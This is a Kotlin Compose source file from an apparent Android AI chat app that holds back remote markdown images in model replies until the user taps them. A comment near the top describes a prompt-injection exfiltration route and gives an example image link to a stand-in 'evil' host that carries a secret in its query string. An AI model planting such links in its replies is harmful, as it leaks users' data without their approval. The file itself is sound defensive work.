package me.rerere.rikkahub.ui.components.richtext

import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.heightIn
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.layout.widthIn
import androidx.compose.material3.Icon
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.Surface
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.saveable.rememberSaveable
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.res.stringResource
import androidx.compose.ui.unit.dp
import me.rerere.hugeicons.HugeIcons
import me.rerere.hugeicons.stroke.Image02
import me.rerere.rikkahub.R
import me.rerere.rikkahub.ui.theme.appSurfaces

/**
 * True when [url] would make the phone fetch from a remote server. A reply (or a page the
 * model read) can plant `![](https://evil/?d=secret)`; loading it automatically sends data out
 * with no tool call and no approval, so remote images wait for a tap.
 */
internal fun isRemoteImageUrl(url: String): Boolean {
    val scheme = url.trim().substringBefore(':', missingDelimiterValue = "").lowercase()
    return scheme == "http" || scheme == "https" || url.trim().startsWith("//")
}

internal fun remoteImageHost(url: String): String =
    url.trim().removePrefix("//").substringAfter("://").substringBefore('/').substringBefore('?')
        .substringAfterLast('@').ifBlank { url.take(40) }

/** A reply image: local, content and data images load at once; remote ones wait for a tap. */
@Composable
internal fun GatedMarkdownImage(url: String, contentDescription: String?, modifier: Modifier = Modifier) {
    var allowed by rememberSaveable(url) { mutableStateOf(!isRemoteImageUrl(url)) }
    if (allowed) {
        ZoomableAsyncImage(
            model = url,
            contentDescription = contentDescription,
            modifier = modifier
                .clip(MaterialTheme.shapes.extraSmall)
                .widthIn(min = 120.dp)
                .heightIn(min = 120.dp),
        )
    } else {
        Surface(
            onClick = { allowed = true },
            shape = MaterialTheme.shapes.small,
            color = MaterialTheme.appSurfaces.raised,
            contentColor = MaterialTheme.colorScheme.onSurface,
            modifier = modifier,
        ) {
            Row(
                verticalAlignment = Alignment.CenterVertically,
                horizontalArrangement = Arrangement.spacedBy(8.dp),
                modifier = Modifier.padding(horizontal = 12.dp, vertical = 10.dp),
            ) {
                Icon(
                    imageVector = HugeIcons.Image02,
                    contentDescription = null,
                    tint = MaterialTheme.colorScheme.onSurfaceVariant,
                    modifier = Modifier.size(18.dp),
                )
                Text(
                    text = stringResource(R.string.image_load_remote, remoteImageHost(url)),
                    style = MaterialTheme.typography.labelLarge,
                )
            }
        }
    }
}

